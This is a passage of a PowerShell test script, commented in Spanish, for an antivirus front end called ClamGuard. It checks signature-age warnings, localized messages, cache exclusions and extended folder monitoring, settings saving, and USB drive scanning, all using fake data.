    if ($fxGate -ne $null) { [void]$fxGate.Set() }
    if ($fxForm -ne $null) { $fxForm.Dispose() }
    Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
}

# Descripcion de la papelera en ingles.
try {
    [ClamGuard.L10n]::Load('en')
    $fxBin = [ClamGuard.ToolsPage]::DescriptionFor([ClamGuard.CleanupKind]::RecycleBin)
    Check 'Herramientas: descripcion de la papelera en ingles' ($fxBin -eq 'Items you have deleted. Review the Recycle Bin first: they cannot be recovered.') $fxBin
} finally {
    [ClamGuard.L10n]::Load('es-ES')
}

# Cancelar con killChildren tambien termina los hijos (como DISM.exe -> DismHost.exe); sin el, el hijo queda vivo.
function Invoke-KcRun([bool]$killChildren) {
    $marker = '-w ' + (Get-Random -Minimum 1500 -Maximum 9000)
    $cts = New-Object System.Threading.CancellationTokenSource
    $cts.CancelAfter(2500)
    $r = [ClamGuard.Proc]::RunStreaming('cmd.exe', "/c ping -n 60 $marker 127.0.0.1 >nul", $null, 120000, $cts.Token, $null, $null, $false, $null, $killChildren)
    $alive = @(Get-CimInstance -Query "SELECT ProcessId FROM Win32_Process WHERE Name = 'PING.EXE' AND CommandLine LIKE '%$marker%'")
    foreach ($p in $alive) { Stop-Process -Id $p.ProcessId -Force -ErrorAction SilentlyContinue }
    return ,@($r.Canceled, $alive.Count)
}
try {
    $kcWith = Invoke-KcRun $true
    $kcWithout = Invoke-KcRun $false
    Check 'RunStreaming con killChildren termina tambien los procesos hijos' ($kcWith[0] -and $kcWith[1] -eq 0 -and $kcWithout[0] -and $kcWithout[1] -eq 1) "con=$($kcWith -join ',') sin=$($kcWithout -join ',')"
} catch {
    Check 'RunStreaming con killChildren se prueba sin errores' $false $_.Exception.Message
}

# --- Antiguedad de las firmas ------------------------------------------------
Section 'Firmas: antiguedad'
function New-FakeVdb([string]$path, [long]$stime) {
    # Cabecera de 512 bytes (ASCII, rellena con espacios) y cuerpo hasta 2 KB.
    $header = 'ClamAV-VDB:01 Dec 2026 10-00 +0000:27000:2000000:90:0123456789abcdef0123456789abcdef:X:test:' + $stime
    $bytes = New-Object byte[] 2048
    for ($i = 0; $i -lt 512; $i++) { $bytes[$i] = 32 }
    $hb = [Text.Encoding]::ASCII.GetBytes($header)
    [Array]::Copy($hb, $bytes, $hb.Length)
    [IO.File]::WriteAllBytes($path, $bytes)
}
function From-Unix([long]$s) { return [DateTimeOffset]::FromUnixTimeSeconds($s).UtcDateTime }
$iacute = [string][char]0xED
$aacute = [string][char]0xE1
$saDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-firmas-' + [Guid]::NewGuid().ToString('N'))
try {
    New-Item -ItemType Directory -Path $saDir | Out-Null
    Check 'Firmas: carpeta vacia sin daily devuelve null' ($null -eq [ClamGuard.SignatureAge]::ReadBuildUtc($saDir))
    Check 'Firmas: carpeta inexistente devuelve null' ($null -eq [ClamGuard.SignatureAge]::ReadBuildUtc((Join-Path $saDir 'no-existe')))

    $cvd = Join-Path $saDir 'daily.cvd'
    $cld = Join-Path $saDir 'daily.cld'
    New-FakeVdb $cvd 1764583200
    $r = [ClamGuard.SignatureAge]::ReadBuildUtc($saDir)
    Check 'Firmas: lee stime de la cabecera de daily.cvd' ($r -ne $null -and $r -eq (From-Unix 1764583200)) "r=$r"

    New-FakeVdb $cld 1764669600
    $r = [ClamGuard.SignatureAge]::ReadBuildUtc($saDir)
    Check 'Firmas: con cld y cvd se queda con la mas reciente (cld)' ($r -eq (From-Unix 1764669600)) "r=$r"
    New-FakeVdb $cvd 1764756000
    $r = [ClamGuard.SignatureAge]::ReadBuildUtc($saDir)
    Check 'Firmas: con cld y cvd se queda con la mas reciente (cvd)' ($r -eq (From-Unix 1764756000)) "r=$r"

    Remove-Item $cld -Force
    $junk = New-Object byte[] 2048
    for ($i = 0; $i -lt $junk.Length; $i++) { $junk[$i] = 7 }
    [IO.File]::WriteAllBytes($cvd, $junk)
    $mtime = [DateTime]::SpecifyKind((Get-Date '2026-11-20 08:30:00'), [DateTimeKind]::Utc)
    [IO.File]::SetLastWriteTimeUtc($cvd, $mtime)
    $r = [ClamGuard.SignatureAge]::ReadBuildUtc($saDir)
    Check 'Firmas: cabecera ilegible usa la fecha de modificacion' ($r -eq $mtime) "r=$r"

    $now = [DateTime]::SpecifyKind((Get-Date '2026-12-09 12:00:00'), [DateTimeKind]::Utc)
    $d = 0
    $f2 = [ClamGuard.SignatureAge]::Evaluate([Nullable[DateTime]]$now.AddDays(-2), $now, [ref]$d)
    Check 'Firmas: 2 dias es Ok' ($f2 -eq [ClamGuard.SignatureFreshness]::Ok -and $d -eq 2) "f=$f2 d=$d"
    $f4 = [ClamGuard.SignatureAge]::Evaluate([Nullable[DateTime]]$now.AddDays(-4), $now, [ref]$d)
    Check 'Firmas: 4 dias es Aging' ($f4 -eq [ClamGuard.SignatureFreshness]::Aging -and $d -eq 4) "f=$f4 d=$d"
    $f8 = [ClamGuard.SignatureAge]::Evaluate([Nullable[DateTime]]$now.AddDays(-8), $now, [ref]$d)
    Check 'Firmas: 8 dias es Stale' ($f8 -eq [ClamGuard.SignatureFreshness]::Stale -and $d -eq 8) "f=$f8 d=$d"
    $f3 = [ClamGuard.SignatureAge]::Evaluate([Nullable[DateTime]]$now.AddDays(-3.5), $now, [ref]$d)
    $f7 = [ClamGuard.SignatureAge]::Evaluate([Nullable[DateTime]]$now.AddDays(-7.5), $now, [ref]$d)
    Check 'Firmas: 3 y 7 dias no superan el umbral' ($f3 -eq [ClamGuard.SignatureFreshness]::Ok -and $f7 -eq [ClamGuard.SignatureFreshness]::Aging) "f3=$f3 f7=$f7"
    $fn = [ClamGuard.SignatureAge]::Evaluate([Nullable[DateTime]]$null, $now, [ref]$d)
    Check 'Firmas: sin fecha es Missing' ($fn -eq [ClamGuard.SignatureFreshness]::Missing) "f=$fn"

    $da = [ClamGuard.SignatureAge]::Describe([ClamGuard.SignatureFreshness]::Aging, 4)
    $ds = [ClamGuard.SignatureAge]::Describe([ClamGuard.SignatureFreshness]::Stale, 8)
    Check 'Firmas: texto amarillo' ($da -eq ('Las firmas tienen 4 d' + $iacute + 'as')) $da
    Check 'Firmas: texto rojo' ($ds -eq ('Las firmas est' + $aacute + 'n desactualizadas (8 d' + $iacute + 'as)')) $ds
    Check 'Firmas: Ok y Missing sin texto' ($null -eq [ClamGuard.SignatureAge]::Describe([ClamGuard.SignatureFreshness]::Ok, 1) -and $null -eq [ClamGuard.SignatureAge]::Describe([ClamGuard.SignatureFreshness]::Missing, 0))
    try {
        [ClamGuard.L10n]::Load('en')
        $da = [ClamGuard.SignatureAge]::Describe([ClamGuard.SignatureFreshness]::Aging, 4)
        $ds = [ClamGuard.SignatureAge]::Describe([ClamGuard.SignatureFreshness]::Stale, 8)
        Check 'Firmas: textos traducidos al ingles' ($da -eq 'Signatures are 4 days old' -and $ds -eq 'Signatures are out of date (8 days)') "$da / $ds"
    } finally {
        [ClamGuard.L10n]::Load('es-ES')
    }
} catch {
    Check 'Firmas: la prueba se ejecuta sin errores' $false $_.Exception.Message
} finally {
    Remove-Item $saDir -Recurse -Force -ErrorAction SilentlyContinue
}

# Ventana principal con un daily.cvd de prueba en la carpeta de datos de prueba.
$saDb = [ClamGuard.AppPaths]::DatabaseDir
$saCvd = Join-Path $saDb 'daily.cvd'
$saMf = $null
try {
    if (-not (Test-Path $saDb)) { New-Item -ItemType Directory -Path $saDb | Out-Null }
    $nowUnix = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    New-FakeVdb $saCvd ($nowUnix - 8 * 86400 - 3600)
    $saMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $p = $saMf.CurrentProblem
    Check 'Firmas: ventana con firmas de hace 8 dias avisa de desactualizadas' ($p -ne $null -and $p.Contains('desactualizadas') -and $p.Contains('(8 d')) "p=$p"

    $updField = [ClamGuard.MainForm].GetField('_updatingSignatures', [Reflection.BindingFlags]'Instance,NonPublic')
    $updField.SetValue($saMf, $true)
    $p = $saMf.CurrentProblem
    Check 'Firmas: mientras se actualiza no se avisa' ($p -eq $null -or -not $p.Contains('Las firmas')) "p=$p"
    $updField.SetValue($saMf, $false)

    New-FakeVdb $saCvd ($nowUnix - 4 * 86400 - 3600)
    # Sin otros problemas (tiempo real activado, motor sin estado) queda el aviso amarillo.
    $saSettings = [ClamGuard.MainForm].GetField('_settings', [Reflection.BindingFlags]'Instance,NonPublic').GetValue($saMf)
    $saSettings.OnAccessEnabled = $true
    $saState = [ClamGuard.StateStore]::Load()
    $p = $saMf.CurrentProblem
    if ([string]::IsNullOrEmpty($saState.EngineStatus) -or $saState.EngineStatus -eq 'ok') {
        Check 'Firmas: ventana con firmas de hace 4 dias avisa en amarillo' ($p -eq ('Las firmas tienen 4 d' + $iacute + 'as')) "p=$p"
    } else {
        Check 'Firmas: ventana con firmas de hace 4 dias no avisa en rojo' ($p -ne $null -and -not $p.Contains('desactualizadas')) "p=$p"
    }

    New-FakeVdb $saCvd ($nowUnix - 3600)
    $p = $saMf.CurrentProblem
    Check 'Firmas: ventana con firmas recientes sin aviso de firmas' ($p -eq $null -or -not $p.Contains('Las firmas')) "p=$p"
} catch {
    Check 'Firmas: la prueba de la ventana se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($saMf -ne $null) { $saMf.Dispose() }
    Remove-Item $saCvd -Force -ErrorAction SilentlyContinue
}

# --- Proteccion: mas carpetas vigiladas -------------------------------------------------
Section 'Proteccion: carpetas vigiladas ampliadas'
try {
    $ppType = $asm.GetType('ClamGuard.PathPatterns')
    Check 'Vigilancia ampliada: existe PathPatterns' ($ppType -ne $null)
    $ex = [ClamGuard.AppPaths]::MonitorExclusions()
    $u = 'C:\Users\a\AppData'
    $cachePaths = @(
        "$u\Local\Google\Chrome\User Data\Default\Cache\x",
        "$u\Local\Google\Chrome\User Data\Profile 1\Code Cache\js\y",
        "$u\Local\Google\Chrome\User Data\Default\GPUCache\data_0",
        "$u\Local\Microsoft\Edge\User Data\Default\Cache\Cache_Data\f_0001",
        "$u\Local\Mozilla\Firefox\Profiles\abc.default-release\cache2\entries\1A2B",
        "$u\Local\Packages\Microsoft.Windows.Photos\LocalState\x.dat",
        "$u\Local\Microsoft\Windows\INetCache\IE\x.htm",
        "$u\Local\Microsoft\Windows\Explorer\thumbcache_256.db",
        "$u\Local\CrashDumps\app.dmp",
        "$u\Local\D3DSCache\a\b.idx",
        "$u\Local\NVIDIA\DXCache\x.bin",
        "$u\Local\AMD\DxCache\x.bin")
    $notExcluded = @($cachePaths | Where-Object { -not [ClamGuard.PathPatterns]::IsExcluded($_, $ex) })
    Check 'Vigilancia ampliada: caches de Chrome, Edge, Firefox y similares excluidas' ($notExcluded.Count -eq 0) ($notExcluded -join ' | ')
    Check 'Vigilancia ampliada: patron con * vale un segmento' ([ClamGuard.PathPatterns]::Matches('C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Cache', 'c:\users\*\appdata\local\google\chrome\user data\*\cache'))
    Check 'Vigilancia ampliada: * no vale dos segmentos' (-not [ClamGuard.PathPatterns]::Matches('C:\Users\a\b\AppData\Local', 'C:\Users\*\AppData\Local'))
    Check 'Vigilancia ampliada: un patron mas largo que la ruta no coincide' (-not [ClamGuard.PathPatterns]::Matches('C:\Users\a\AppData', 'C:\Users\*\AppData\Local'))
    Check 'Vigilancia ampliada: nombre parecido no coincide' (-not [ClamGuard.PathPatterns]::Matches('C:\Users\a\AppData\Local\Packages2\x', 'C:\Users\*\AppData\Local\Packages'))
    Check 'Vigilancia ampliada: AppData\Roaming\evil.exe no excluida' (-not [ClamGuard.PathPatterns]::IsExcluded("$u\Roaming\evil.exe", $ex))
    Check 'Vigilancia ampliada: AppData\Local\Programs no excluida' (-not [ClamGuard.PathPatterns]::IsExcluded("$u\Local\Programs\x\x.exe", $ex))
    Check 'Vigilancia ampliada: Chrome fuera de las caches no excluido' (-not [ClamGuard.PathPatterns]::IsExcluded("$u\Local\Google\Chrome\User Data\Default\Extensions\x\a.js", $ex))
    Check 'Vigilancia ampliada: adjuntos de Outlook no excluidos' (-not [ClamGuard.PathPatterns]::IsExcluded("$u\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12\factura.exe", $ex))
    Check 'Vigilancia ampliada: la carpeta temporal sigue vigilada' (-not [ClamGuard.PathPatterns]::IsExcluded("$u\Local\Temp\x.exe", $ex))
    Check 'Vigilancia ampliada: carpeta de datos de ClamGuard excluida' ([ClamGuard.PathPatterns]::IsExcluded((Join-Path ([ClamGuard.AppPaths]::DataDir) 'quarantine\x.exe'), $ex))
    $pd = [Environment]::GetFolderPath('CommonApplicationData')
    Check 'Vigilancia ampliada: carpeta de Windows Defender excluida' ([ClamGuard.PathPatterns]::IsExcluded("$pd\Microsoft\Windows Defender\Scans\x", $ex))
    Check 'Vigilancia ampliada: el residente descarta las caches' ([ClamGuard.FileMonitor]::IsIgnoredPath("$u\Local\Google\Chrome\User Data\Default\Cache\x"))
    Check 'Vigilancia ampliada: el residente no descarta AppData\Roaming' (-not [ClamGuard.FileMonitor]::IsIgnoredPath("$u\Roaming\evil.exe"))
    # Patrones partidos una sola vez (camino caliente del residente): mismo resultado que la lista.
    $cset = [ClamGuard.PathPatterns]::Compile($ex)
    $cmpPaths = $cachePaths + @("$u\Roaming\evil.exe", "$u\Local\Programs\x\x.exe",
        "$u\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12\factura.exe", "$u\Local\Temp\x.exe",
        "$pd\Microsoft\Windows Defender\Scans\x", 'C:\Users\a\AppData\Local\Packages2\x', 'C:\', 'C:\Users\a\AppData')
    $cmpDiff = @($cmpPaths | Where-Object { [ClamGuard.PathPatterns]::IsExcluded($_, $cset) -ne [ClamGuard.PathPatterns]::IsExcluded($_, $ex) })
    Check 'Vigilancia ampliada: patrones precompilados dan el mismo resultado' ($cset -ne $null -and $cset.Count -eq $ex.Count -and $cmpDiff.Count -eq 0) ($cmpDiff -join ' | ')
    Check 'Vigilancia ampliada: patrones precompilados con la carpeta de datos' ([ClamGuard.PathPatterns]::IsExcluded((Join-Path ([ClamGuard.AppPaths]::DataDir) 'quarantine\x.exe'), $cset))
    Check 'Vigilancia ampliada: patrones precompilados vacios o nulos no excluyen' (-not [ClamGuard.PathPatterns]::IsExcluded('C:\x', [ClamGuard.PathPatterns]::Compile($null)) -and -not [ClamGuard.PathPatterns]::IsExcluded('', $cset))
    $ro1 = [ClamGuard.AppPaths]::RootOnlyMonitorPaths(); $ro1.Add('C:\Otra')
    $ro2 = [ClamGuard.AppPaths]::RootOnlyMonitorPaths()
    Check 'Vigilancia ampliada: la lista de solo raiz guardada no se altera desde fuera' ($ro2.Count -eq 1 -and $ro2[0] -ieq $pd -and -not [ClamGuard.AppPaths]::IsRootOnlyMonitorPath('C:\Otra')) ($ro2 -join ' | ')

    Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class FakeUserFolders : ClamGuard.IUserFolders
{
    public List<string> Profiles = new List<string>();
    public Dictionary<string, string> Shell = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
    public IList<string> ProfileDirectories() { return Profiles; }
    public string ShellFolder(string profileDir, string valueName)
    {
        string v;
        return Shell.TryGetValue(profileDir + "|" + valueName, out v) ? v : null;
    }
}
"@
    $fake = New-Object FakeUserFolders
    $fake.Profiles.Add('C:\Users\ana'); $fake.Profiles.Add('C:\Users\luis'); $fake.Profiles.Add('C:\Users\ANA')
    $fake.Shell['C:\Users\ana|Desktop'] = 'D:\OneDrive\Escritorio'
    $fake.Shell['C:\Users\ana|Personal'] = 'C:\Users\ana\AppData\Roaming'
    $extended = [ClamGuard.AppPaths]::ExtendedMonitorPaths($fake)
    $has = { param($p) @($extended | Where-Object { $_ -ieq $p }).Count -eq 1 }
    $startup = 'AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'
    Check 'Vigilancia ampliada: Escritorio redirigido' (& $has 'D:\OneDrive\Escritorio') ($extended -join ' | ')
    Check 'Vigilancia ampliada: sin redirigir, Escritorio por defecto' ((& $has 'C:\Users\luis\Desktop') -and -not (& $has 'C:\Users\ana\Desktop'))
    Check 'Vigilancia ampliada: Documentos por defecto' (& $has 'C:\Users\luis\Documents')
    Check 'Vigilancia ampliada: Inicio de los dos usuarios' ((& $has "C:\Users\ana\$startup") -and (& $has "C:\Users\luis\$startup"))
    Check 'Vigilancia ampliada: Inicio comun' (& $has "$pd\Microsoft\Windows\Start Menu\Programs\StartUp")
    Check 'Vigilancia ampliada: AppData Roaming y Local' ((& $has 'C:\Users\luis\AppData\Roaming') -and (& $has 'C:\Users\luis\AppData\Local'))
    Check 'Vigilancia ampliada: adjuntos de Outlook' ((& $has 'C:\Users\ana\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook') -and (& $has 'C:\Users\luis\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook'))
    Check 'Vigilancia ampliada: raiz de ProgramData' (& $has $pd)
    Check 'Vigilancia ampliada: carpeta Public' (@($extended | Where-Object { $_ -like '*\Users\Public' -or $_ -ieq $env:PUBLIC }).Count -eq 1)
    $distinct = @($extended | ForEach-Object { $_.ToLowerInvariant() } | Select-Object -Unique)
    Check 'Vigilancia ampliada: sin duplicados' ($distinct.Count -eq $extended.Count) ("$($distinct.Count) de $($extended.Count)")

    # EffectiveMonitorPaths con perfiles falsos que existen en la carpeta de prueba.
    $pr = Join-Path $work 'perfiles\ana'
    foreach ($d in 'AppData\Roaming', 'AppData\Local', 'Desktop', 'Documents', 'Downloads') { New-Item -ItemType Directory -Force -Path (Join-Path $pr $d) | Out-Null }
    $fake2 = New-Object FakeUserFolders
    $fake2.Profiles.Add($pr)
    $es = New-Object ClamGuard.AppSettings
    Check 'Vigilancia ampliada: activada por defecto' ($es.MonitorExtendedPaths)
    $es.MonitorAllProfiles = $false
    $es.MonitorPaths = New-Object 'System.Collections.Generic.List[string]'
    $es.MonitorPaths.Add((Join-Path $pr 'Desktop'))
    $es.MonitorPaths.Add((Join-Path $pr 'AppData\Roaming'))
    $before = [ClamGuard.AppPaths]::BaseMonitorPaths($es)
    $effOn = [ClamGuard.AppPaths]::EffectiveMonitorPaths($es, $fake2)
    $onDistinct = @($effOn | ForEach-Object { $_.ToLowerInvariant() } | Select-Object -Unique)
    Check 'Vigilancia ampliada: incluida en las rutas efectivas' (@($effOn | Where-Object { $_ -ieq (Join-Path $pr 'AppData\Local') }).Count -eq 1) ($effOn -join ' | ')
    Check 'Vigilancia ampliada: rutas efectivas sin duplicados' ($onDistinct.Count -eq $effOn.Count) ($effOn -join ' | ')
    Check 'Vigilancia ampliada: no se anaden rutas que no existen' (@($effOn | Where-Object { -not (Test-Path -LiteralPath $_) }).Count -eq 0)
    $es.MonitorExtendedPaths = $false
    $effOff = [ClamGuard.AppPaths]::EffectiveMonitorPaths($es, $fake2)
    Check 'Vigilancia ampliada: desactivada, rutas como antes' ((($effOff -join '|') -eq ($before -join '|')) -and $effOff.Count -eq 2) ($effOff -join ' | ')

    $ser = New-Object System.Runtime.Serialization.Json.DataContractJsonSerializer ([ClamGuard.AppSettings])
    $ms = New-Object IO.MemoryStream (,[Text.Encoding]::UTF8.GetBytes('{"SettingsVersion":3}'))
    $old = $ser.ReadObject($ms)
    Check 'Vigilancia ampliada: configuracion antigua sin el valor queda activada' ($old.MonitorExtendedPaths)

    # Solo la raiz de ProgramData; carpetas anidadas sin vigilante propio.
    Check 'Vigilancia ampliada: ProgramData solo en su raiz' ([ClamGuard.AppPaths]::IsRootOnlyMonitorPath($pd) -and -not [ClamGuard.AppPaths]::IsRootOnlyMonitorPath("$pd\Microsoft"))
    $wl = New-Object 'System.Collections.Generic.List[string]'
    foreach ($p in @($pd, "$pd\Microsoft\Windows\Start Menu\Programs\StartUp", 'C:\Users\a\AppData\Local', 'C:\Users\a\AppData\Local\Temp')) { $wl.Add($p) }
    $roots = [ClamGuard.FileMonitor]::WatchRoots($wl)
    Check 'Vigilancia ampliada: un vigilante por carpeta no anidada' ($roots.Count -eq 3 -and $roots.Contains("$pd\Microsoft\Windows\Start Menu\Programs\StartUp") -and -not $roots.Contains('C:\Users\a\AppData\Local\Temp')) ($roots -join ' | ')

    # Analisis completo tras perder eventos: sin caches y sin recorrer ProgramData.
    $rs = Join-Path $work 'rescan\Local'
    $cacheDir = Join-Path $rs 'Google\Chrome\User Data\Default\Cache'
    New-Item -ItemType Directory -Force -Path $cacheDir, (Join-Path $rs 'Programs\app') | Out-Null
    Set-Content (Join-Path $cacheDir 'c.bin') 'x'
    Set-Content (Join-Path $rs 'Google\Chrome\User Data\Default\Preferences') 'x'
    Set-Content (Join-Path $rs 'Programs\app\a.exe') 'x'
    Set-Content (Join-Path $rs 'top.exe') 'x'
    $inet = Join-Path $rs 'Microsoft\Windows\INetCache'
    New-Item -ItemType Directory -Force -Path (Join-Path $inet 'IE'), (Join-Path $inet 'Content.Outlook\AB12') | Out-Null
    Set-Content (Join-Path $inet 'IE\x.htm') 'x'
    Set-Content (Join-Path $inet 'Content.Outlook\AB12\factura.exe') 'x'
    $pats = New-Object 'System.Collections.Generic.List[string]'
    $pats.Add("$rs\Google\Chrome\User Data\*\Cache")
    $pats.Add("$rs\Microsoft\Windows\INetCache")
    $pats.Add("!$rs\Microsoft\Windows\INetCache\Content.Outlook")
    $targets = [ClamGuard.FileMonitor]::RescanTargets($rs, $false, $pats)
    Check 'Vigilancia ampliada: el analisis completo incluye los adjuntos de Outlook pero no el resto de INetCache' ($targets.Contains((Join-Path $inet 'Content.Outlook')) -and @($targets | Where-Object { $_ -like "$inet\IE*" -or $_ -ieq $inet }).Count -eq 0) ($targets -join ' | ')
    $inCache = @($targets | Where-Object { $_ -like "$cacheDir*" -or $cacheDir -like "$_*" })
    Check 'Vigilancia ampliada: el analisis completo omite las caches' ($inCache.Count -eq 0) ($targets -join ' | ')
    Check 'Vigilancia ampliada: el analisis completo incluye el resto' ($targets.Contains((Join-Path $rs 'Programs')) -and $targets.Contains((Join-Path $rs 'top.exe')) -and $targets.Contains((Join-Path $rs 'Google\Chrome\User Data\Default\Preferences'))) ($targets -join ' | ')
    $rootOnly = [ClamGuard.FileMonitor]::RescanTargets($rs, $true, $pats)
    Check 'Vigilancia ampliada: el analisis de una raiz sin subcarpetas solo toma sus archivos' ($rootOnly.Count -eq 1 -and $rootOnly[0] -eq (Join-Path $rs 'top.exe')) ($rootOnly -join ' | ')
} catch {
    Check 'Vigilancia ampliada: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

try {
    $pair = New-SettingsTestPage
    $xForm = $pair[0]; $xPage = $pair[1]
    $origExt = $cgSettings.MonitorExtendedPaths
    Check 'Ajustes: interruptor de vigilancia ampliada con el valor guardado' ($xPage.ExtendedPathsToggle -ne $null -and $xPage.ExtendedPathsToggle.Checked -eq $origExt)
    $xPage.ExtendedPathsToggle.Toggle()
    $saved = $xPage.TrySave()
    $onDisk = [ClamGuard.AppSettings]::Load()
    Check 'Ajustes: la vigilancia ampliada se guarda' ($saved -and $onDisk.MonitorExtendedPaths -eq (-not $origExt)) "saved=$saved disco=$($onDisk.MonitorExtendedPaths)"
    $xPage.ExtendedPathsToggle.Toggle()
    $saved = $xPage.TrySave()
    Check 'Ajustes: la vigilancia ampliada se vuelve a leer' ($saved -and ([ClamGuard.AppSettings]::Load()).MonitorExtendedPaths -eq $origExt)
    $xForm.Dispose()
} catch {
    Check 'Ajustes: la prueba de vigilancia ampliada se ejecuta sin errores' $false $_.Exception.Message
}
$extKey = 'Vigilar tambi' + [char]0xE9 + 'n AppData, Inicio, ProgramData y adjuntos de Outlook'
Check 'Vigilancia ampliada: texto traducido al ingles' ($enDict.ContainsKey($extKey) -and $enDict[$extKey] -eq 'Also watch AppData, Startup, ProgramData and Outlook attachments')

Section 'Proteccion: discos USB externos'
try {
    Add-Type -ReferencedAssemblies $refDll, 'System.Runtime.Serialization' -TypeDefinition @"
using System;
using System.Collections.Generic;
using System.Threading;
public class FakeUsb
{
    public List<ClamGuard.UsbVolume> Volumes = new List<ClamGuard.UsbVolume>();
    public List<string> Scanned = new List<string>();
    public int Changes;
    public IList<ClamGuard.UsbVolume> Source() { return new List<ClamGuard.UsbVolume>(Volumes); }
    public void Scan(ClamGuard.UsbVolume v) { lock (Scanned) { Scanned.Add(v.Root); } }
    public void Attach(ClamGuard.RemovableDriveWatcher w)
    {
        w.VolumeSource = Source;
        w.ScanAction = Scan;
        w.RootsChanged += delegate { Interlocked.Increment(ref Changes); };
    }
    public static ClamGuard.UsbVolume Volume(string root, string serial, bool isFixed)
    {
        ClamGuard.UsbVolume v = new ClamGuard.UsbVolume();
        v.Root = root; v.Serial = serial; v.IsFixed = isFixed;
        return v;
    }
    public static Func<ClamGuard.AppSettings> Fixed(ClamGuard.AppSettings s) { return delegate { return s; }; }
}
public class UsbOkNotifier : ClamGuard.IDeviceRemovalNotifier
{
    public event Action<string> QueryRemove;
    public event Action<string> QueryRemoveFailed;
    public event Action<string> RemoveComplete;
    public bool Track(string root) { return true; }
    public void Untrack(string root) { }
    public void Unused() { if (QueryRemove != null || QueryRemoveFailed != null || RemoveComplete != null) { } }
}
"@
    $us = New-Object ClamGuard.AppSettings
    $us.ScanRemovableDrives = $true
    $fu = New-Object FakeUsb
    $rw = New-Object ClamGuard.RemovableDriveWatcher ([FakeUsb]::Fixed($us)), ([Threading.CancellationToken]::None)
    $fu.Attach($rw)
    # Solo se vigila una unidad con avisos de expulsion registrados.
    $rw.RemovalNotifier = New-Object UsbOkNotifier

    # Disco fijo por USB conectado: se analiza y se vigila.
    $fu.Volumes.Add([FakeUsb]::Volume('X:\', '1234ABCD', $true))
    $rw.Poll()
    Check 'USB: un disco fijo por USB nuevo se analiza' ($fu.Scanned.Count -eq 1 -and $fu.Scanned[0] -eq 'X:\') ($fu.Scanned -join ' | ')
    Check 'USB: el disco entra en las raices conectadas' ($rw.ConnectedRoots.Count -eq 1 -and $rw.ConnectedRoots[0] -eq 'X:\') ($rw.ConnectedRoots -join ' | ')
    Check 'USB: al conectarlo salta RootsChanged' ($fu.Changes -eq 1) "cambios=$($fu.Changes)"
    $rw.Poll()
    Check 'USB: sigue conectado, no se vuelve a analizar ni a avisar' ($fu.Scanned.Count -eq 1 -and $fu.Changes -eq 1) "analisis=$($fu.Scanned.Count) cambios=$($fu.Changes)"

    # Al quitarlo sale de las raices y avisa.
    $fu.Volumes.Clear()
    $rw.Poll()
    Check 'USB: al quitarlo sale de las raices conectadas' ($rw.ConnectedRoots.Count -eq 0) ($rw.ConnectedRoots -join ' | ')
    Check 'USB: al quitarlo salta RootsChanged' ($fu.Changes -eq 2) "cambios=$($fu.Changes)"
    $fu.Volumes.Add([FakeUsb]::Volume('X:\', '1234ABCD', $true))
    $rw.Poll()
    Check 'USB: al volver a conectarlo se analiza otra vez' ($fu.Scanned.Count -eq 2 -and $rw.ConnectedRoots.Count -eq 1) "analisis=$($fu.Scanned.Count)"
    $fu.Volumes.Clear(); $rw.Poll()

    # Unidad del sistema y de los datos de ClamGuard: nunca, aunque esten en USB.
    $sysRoot = [IO.Path]::GetPathRoot([Environment]::SystemDirectory)
    $dataRoot = [IO.Path]::GetPathRoot([ClamGuard.AppPaths]::DataDir)
    $before = $fu.Scanned.Count; $chg = $fu.Changes
    $fu.Volumes.Add([FakeUsb]::Volume($sysRoot, 'AAAA0001', $true))
    $fu.Volumes.Add([FakeUsb]::Volume($dataRoot.ToLowerInvariant(), 'AAAA0002', $false))
    $fu.Volumes.Add([FakeUsb]::Volume('', 'AAAA0003', $false))
    $fu.Volumes.Add([FakeUsb]::Volume($null, 'AAAA0004', $true))
    $rw.Poll()
    Check 'USB: la unidad del sistema (Windows To Go), la de datos y las sin letra nunca se tratan' ($fu.Scanned.Count -eq $before -and $rw.ConnectedRoots.Count -eq 0 -and $fu.Changes -eq $chg) ($fu.Scanned -join ' | ')
    $fu.Volumes.Clear()

    # Clasificacion de las unidades de la fuente por defecto.
    $usbSet = New-Object 'System.Collections.Generic.HashSet[string]' ([StringComparer]::OrdinalIgnoreCase)
    $none = [ClamGuard.RemovableDriveWatcher]::Classify('Y:\', [IO.DriveType]::Fixed, $true, 'S1', $usbSet)
    Check 'USB: un disco fijo que no es USB se ignora' ($none -eq $null)
    [void]$usbSet.Add('Y:\')
    $fx = [ClamGuard.RemovableDriveWatcher]::Classify('Y:\', [IO.DriveType]::Fixed, $true, 'S1', $usbSet)
    Check 'USB: un disco fijo en bus USB cuenta como USB' ($fx -ne $null -and $fx.IsFixed -and $fx.Root -eq 'Y:\' -and $fx.Serial -eq 'S1')
    $rm = [ClamGuard.RemovableDriveWatcher]::Classify('Z:\', [IO.DriveType]::Removable, $true, 'S2', $usbSet)
    Check 'USB: una unidad extraible cuenta como USB' ($rm -ne $null -and -not $rm.IsFixed)
    Check 'USB: una unidad no lista (BitLocker bloqueada) se salta' (([ClamGuard.RemovableDriveWatcher]::Classify('Z:\', [IO.DriveType]::Removable, $false, 'S2', $usbSet)) -eq $null -and ([ClamGuard.RemovableDriveWatcher]::Classify('Y:\', [IO.DriveType]::Fixed, $false, 'S1', $usbSet)) -eq $null)
    Check 'USB: unidades de red y CD no cuentan' (([ClamGuard.RemovableDriveWatcher]::Classify('N:\', [IO.DriveType]::Network, $true, 'S3', $usbSet)) -eq $null -and ([ClamGuard.RemovableDriveWatcher]::Classify('D:\', [IO.DriveType]::CDRom, $true, 'S4', $usbSet)) -eq $null)

    # Desactivar el analisis de unidades extraibles deja de vigilarlas.
    $fu.Volumes.Add([FakeUsb]::Volume('W:\', 'BBBB0001', $false))
    $rw.Poll()
    $chg = $fu.Changes
    $us.ScanRemovableDrives = $false
